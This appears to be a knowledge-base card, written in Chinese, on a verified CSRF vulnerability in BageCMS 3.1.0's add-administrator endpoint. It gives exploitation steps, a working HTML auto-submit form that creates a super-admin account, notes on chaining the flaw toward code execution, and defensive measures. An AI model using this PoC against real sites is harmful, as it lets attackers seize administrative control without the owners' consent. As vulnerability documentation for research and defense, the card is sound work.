---
id: web-generic-csrf-bagecms-admin-create-no-token-add-super-admin
title: BageCMS 3.1.0 后台添加管理员接口无 CSRF Token，诱导已登录管理员访问恶意页即可写入超级管理员
type: scenario
domain: web
path: web/generic/csrf
technique: bagecms-admin-create-csrf-add-super-admin
tags:
- php
- bagecms
- cms
- csrf
- admin
- add-user
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: BageCMS 3.1.0
verification:
  verified_by: verifier-V891
  verified_at: '2026-11-17T05:16:32+08:00'
  notes: 已对照原文与 29 张截图核对：接口 POST index.php?r=admini/admin/create 无 Token，Admin[group_id]=1 创建超级管理，原文实测新增 ID 7/用户 1，字段与 POC 一致；版本 BageCMS3.1.0 见系统信息截图
url: /docs/web/generic/csrf/web-generic-csrf-bagecms-admin-create-no-token-add-super-admin/
draft: false
kb_aliases:
- BageCMS CSRF
- 八哥CMS 添加管理员 CSRF
- admin/admin/create 无 Token
- r=admini/admin/create 跨站添加超管
- 后台 CSRF 添加用户
---

## 一句话结论

BageCMS 3.1.0 后台「用户 → 添加管理员」（`index.php?r=admini/admin/create`）的创建请求没有任何 CSRF Token，服务端只凭会话 Cookie 识别管理员、不校验请求来源；攻击者构造一个自动提交的跨站表单，诱导已登录后台的管理员访问，就能以管理员的身份与权限新建一个用户组为「超级管理」的管理员账号，随后用自己设定的口令登录后台。

## 原理

- **接口与字段**：抓包可见添加管理员为 `POST /upload/index.php?r=admini/admin/create`，表单体直接携带 `Admin[$username]`、`Admin[$password]`、`Admin[$email]`、`Admin[$group_id]` 等字段，其中 `Admin[$group_id]=1` 对应「超级管理」用户组。也就是说新建账号的用户名、口令、权限组全部由请求方指定。
- **为什么跨站能成功**：BageCMS 基于 Yii 的会话机制，后台身份只靠浏览器携带的 `PHPSESSID` 识别；该接口的参数里没有 token/验证码/二次确认类字段，文章实测的跨站 POC 提交成功，说明服务端既不校验 CSRF Token，也不校验 `Referer`/`Origin`。浏览器对跨站表单 POST 会自动带上目标域的会话 Cookie，因此恶意页面发起的请求与管理员本人操作在后端看来没有区别。
- **危害路径**：新增账号被写入管理员表并在「管理员列表」中可见（原文实测新增 ID 7、用户组「超级管理」），攻击者掌握其用户名/口令后即可直接登录后台，取得与管理员等价（甚至完全受控）的权限；若后续再配合后台模板编辑等功能，可直接升级为代码执行。

## 触发条件

- 目标为 BageCMS 3.1.0（后台路由为 `r=admini/admin/create` 形式），且后台「添加管理员」接口未加入 CSRF Token / 来源校验。
- 管理员当前已登录后台且会话有效，并访问了攻击者控制或可投放的页面。
- 浏览器未通过 SameSite 等策略阻断跨站携带会话 Cookie（原文 2021 年测试环境即成立）。

## 利用步骤

1. 登录后台，在「用户 → 管理员列表 → 录入」填写添加管理员表单并提交，用 Burp 抓取 `POST index.php?r=admini/admin/create` 请求。
2. 用 Burp 的「CSRF PoC generator」生成 HTML，或手工构造自动提交表单，字段取 `Admin[$username]`、`Admin[$password]`、`Admin[$email]`、`Admin[$group_id]=1` 等。
3. 把 HTML 放到攻击者站点/钓鱼页，诱导已登录后台的管理员打开（也可结合存储型 XSS 投放）。
4. 管理员浏览器以自身会话提交表单，服务端创建新管理员；回到「管理员列表」可看到新账号（原文为 ID 7、用户组「超级管理」）。
5. 攻击者用自设的用户名/口令登录 `index.php?r=admini/public/login` 后台。

## PoC

```html
<html>
<body>
<form action="http://target/upload/index.php?r=admini/admin/create" method="POST">
<input type="hidden" name="Admin[$username]" value="attacker" />
<input type="hidden" name="Admin[$password]" value="P@ssw0rd" />
<input type="hidden" name="Admin[$email]" value="a@a.com" />
<input type="hidden" name="Admin[$group_id]" value="1" />
<input type="hidden" name="Admin[$realname]" value="" />
<input type="hidden" name="Admin[$telephone]" value="" />
<input type="hidden" name="Admin[$mobile]" value="" />
<input type="hidden" name="Admin[$qq]" value="0" />
<input type="hidden" name="Admin[$notebook]" value="" />
<input type="hidden" name="Admin[$status_is]" value="Y" />
<input type="hidden" name="Admin[$submit]" value="submit" />
<input type="submit" value="Submit request" />
</form>
</body>
</html>
```

原文 POC 各字段值均为 1，提交后管理员列表出现新账号（用户「1」、组「超级管理」），证明跨站创建成功。

## 变体与关联

- 同一后台的其他管理动作（删除管理员、改权限、站点设置保存等）若同样无 Token，也可用同一套跨站表单手法触发；本文只实测了添加管理员。
- 与库内 `web-generic-csrf-wuzhicms-admin-power-add-frontend-account` 对比：两者都是「后台添加管理员无 Token」，但 wuzhicms 卡依赖前台自注册账号再提权，本卡是直接跨站创建带超级管理组的新账号，产品与参数结构不同。
- 与库内 `web-generic-csrf-ofcms-template-save-arbitrary-file-write` 一类「CSRF + 后台文件写」卡片可组合：若 CSRF 能驱动模板保存，等同于跨站 RCE。

## 检测与防御

- 所有后台状态变更接口加 CSRF Token（与会话绑定、一次性），并校验 `Origin`/`Referer`；会话 Cookie 设置 `SameSite=Lax/Strict`。
- 添加管理员等敏感操作要求重新输入当前口令或二次认证，并对新账号默认最低权限、需要审批。
- 后台登录/新增管理员行为记审计日志，对「会话 IP/UA 突变后立即新增管理员」告警。
- 对管理员浏览器侧：后台操作使用独立浏览器配置，避免在同一浏览器中访问不可信页面。
